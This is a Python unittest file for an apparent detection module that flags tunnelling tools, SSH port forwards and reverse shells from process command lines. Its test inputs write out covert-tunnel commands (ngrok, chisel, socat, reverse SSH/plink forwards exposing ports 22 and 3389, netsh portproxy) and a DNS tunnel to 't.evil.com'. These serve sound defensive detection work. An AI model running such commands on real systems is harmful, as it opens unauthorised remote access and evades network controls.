import unittest

from antiteleware import tunnels


class TestTunnelSignals(unittest.TestCase):
    def test_tunnel_tools(self):
        self.assertIn("tunnel_tool", tunnels.tunnel_signals("ngrok", "ngrok tcp 22"))
        self.assertIn("tunnel_tool",
                      tunnels.tunnel_signals("chisel", "chisel client x"))
        self.assertIn("tunnel_tool",
                      tunnels.tunnel_signals("python3", "/usr/bin/socat tcp-l:9 -"))

    def test_dns_tunnel(self):
        sig = tunnels.tunnel_signals("iodine", "iodine -f t.evil.com")
        self.assertIn("dns_tunnel_tool", sig)
        self.assertNotIn("tunnel_tool", sig)

    def test_ssh_forward_variants(self):
        self.assertIn("ssh_port_forward",
                      tunnels.tunnel_signals("ssh", "ssh -R 9000:localhost:22 h"))
        self.assertIn("ssh_port_forward",
                      tunnels.tunnel_signals("ssh", "ssh -D1080 jump"))
        self.assertIn("ssh_port_forward",
                      tunnels.tunnel_signals("ssh", "ssh -w0:0 vpn"))

    def test_plain_ssh_not_flagged(self):
        self.assertEqual(tunnels.tunnel_signals("ssh", "ssh user@host"), [])

    def test_unrelated(self):
        self.assertEqual(tunnels.tunnel_signals("nginx", "nginx -g daemon"), [])

    def test_windows_exe_names(self):
        self.assertIn("tunnel_tool",
                      tunnels.tunnel_signals("ngrok.exe", "ngrok.exe tcp 3389"))
        self.assertIn("tunnel_tool", tunnels.tunnel_signals(
            "chisel.exe", r"C:\tools\chisel.exe client x"))

    def test_plink_reverse(self):
        self.assertIn("ssh_port_forward", tunnels.tunnel_signals(
            "plink.exe", r"plink.exe -R 9000:127.0.0.1:3389 u@h"))

    def test_netsh_portproxy(self):
        self.assertIn("tunnel_tool", tunnels.tunnel_signals(
            "netsh.exe",
            "netsh interface portproxy add v4tov4 listenport=8080 connectaddress=10.0.0.9"))
        self.assertEqual(tunnels.tunnel_signals("netsh.exe", "netsh wlan show"), [])


class TestReverseShell(unittest.TestCase):
    def test_match(self):
        self.assertTrue(tunnels.is_reverse_shell(["555"], ["111", "555"]))

    def test_no_match(self):
        self.assertFalse(tunnels.is_reverse_shell(["999"], ["111", "555"]))
        self.assertFalse(tunnels.is_reverse_shell([], ["111"]))


if __name__ == "__main__":
    unittest.main()
